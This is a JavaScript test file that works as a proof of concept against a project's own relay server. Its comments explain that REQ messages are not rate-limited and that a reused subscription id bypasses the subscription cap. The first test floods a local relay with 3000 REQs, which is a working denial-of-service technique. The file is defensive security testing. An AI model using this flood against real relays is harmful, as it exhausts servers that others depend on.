// PoC: the relay rate-limits EVENT messages (120/min per connection) but applies NO limit at all to
// REQ messages. A single connection can issue an unbounded number of REQ messages, and by REUSING
// one subscription id it also sidesteps the MAX_SUBS (20) cap, because `c.subs.has(sid)` is true for
// a repeat. Every REQ runs a full `[...events.values()].filter(...).sort(...)` over the whole store
// (up to MAX_EVENTS = 50_000) for each of up to 10 filters. One cheap client thus forces the relay
// into O(store) work per message, as fast as it can write bytes: a CPU/latency exhaustion DoS.
//
// src/relay/server.mjs: the EVENT branch does `if (++c.count > RATE_EVENTS_PER_MINUTE) ...`; the REQ
// branch has no counter. The MAX_SUBS guard is `if (!c.subs.has(sid) && c.subs.size >= MAX_SUBS)`.
import { test } from "node:test";
import assert from "node:assert/strict";
import ws from "ws";
import { startRelay } from "../../src/relay/server.mjs";
import { signEvent, newBoardKey } from "../../src/board/nostr.mjs";
import { KIND } from "../../src/board/events.mjs";

const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const open = (url, headers) => new Promise((res) => { const c = new ws(url, headers ? { headers } : {}); c.on("error", () => {}); c.on("open", () => res(c)); });

test("REQ messages are not rate-limited and a reused sid bypasses MAX_SUBS", async () => {
  const relay = await startRelay({ port: 0 });
  try {
    // Fill the store a little (events help make each scan non-trivial).
    const pub = await open(relay.url);
    for (let i = 0; i < 100; i++) pub.send(JSON.stringify(["EVENT", signEvent(newBoardKey(), { kind: KIND.REQUEST, tags: [["t", "tidelock"]], content: "{}" })]));
    await wait(500);
    pub.close();

    // One connection, one reused sid, a flood of REQ.
    const c = await open(relay.url);
    let eose = 0, closed = 0;
    c.on("message", (m) => { const a = JSON.parse(m); if (a[0] === "EOSE") eose++; if (a[0] === "CLOSED") closed++; });
    const N = 3000;
    for (let i = 0; i < N; i++) c.send(JSON.stringify(["REQ", "x", [{ kinds: [KIND.REQUEST] }]]));
    await wait(2500);
    c.close();

    // Every single REQ was fully processed (an EOSE each): no throttle, no CLOSED for rate/subs.
    assert.equal(closed, 0, "a reused sid is never rejected by MAX_SUBS");
    assert.ok(eose >= N * 0.9, `expected ~${N} full scans, got ${eose} EOSE`);
    // Contrast: the same connection's EVENTs would be cut off at 120/min. REQ has no such ceiling.
    assert.ok(eose > 120, "REQ processing far exceeds the EVENT rate ceiling (120/min)");
  } finally {
    relay.close();
  }
});

test("distinct new sids ARE capped at MAX_SUBS (shows the asymmetry the attacker avoids)", async () => {
  const relay = await startRelay({ port: 0 });
  try {
    const c = await open(relay.url);
    let eose = 0, closed = 0;
    c.on("message", (m) => { const a = JSON.parse(m); if (a[0] === "EOSE") eose++; if (a[0] === "CLOSED") closed++; });
    for (let i = 0; i < 200; i++) c.send(JSON.stringify(["REQ", "s" + i, [{ kinds: [KIND.REQUEST] }]]));
    await wait(600);
    c.close();
    assert.ok(eose <= 20, `distinct sids capped at MAX_SUBS=20, got ${eose}`);
    assert.ok(closed >= 150, "the rest are CLOSED: too many subscriptions");
  } finally {
    relay.close();
  }
});
